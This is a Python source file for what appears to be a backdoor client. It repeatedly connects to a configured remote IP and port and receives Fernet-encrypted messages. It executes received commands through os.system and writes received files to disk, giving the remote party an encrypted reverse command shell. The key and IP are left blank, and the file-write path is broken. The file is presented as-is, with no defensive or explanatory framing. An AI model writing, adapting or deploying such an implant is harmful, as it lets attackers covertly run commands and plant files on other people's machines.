import socket
from cryptography.fernet import Fernet, InvalidToken
import os
import time

def wait_for_available_connction(s: socket.socket, ip: str, port: int):
    while True:
        try:
            s.connect((ip, port))
            break
        except ConnectionRefusedError:
            continue


KEY = b''
IP = ""
PORT = 8888
SOCKET = socket.socket()
fernet = Fernet(KEY)

wait_for_available_connction(SOCKET, IP, PORT)

while True:
    try:
        header = fernet.decrypt(SOCKET.recv(1024)).decode()
        match header:
            case "CMD":
                cmd = fernet.decrypt(SOCKET.recv(256)).decode()
                status = os.system(cmd)
            case "FSE":
                file_bytes = b""
                with open("/home/", "wb") as file:
                    while file_bytes[-5:] != b"[END]":
                        data = SOCKET.recv(1024)
                        file_bytes += data
                    file.write(fernet.decrypt(file_bytes))
    except ConnectionResetError:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)
    except InvalidToken:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)

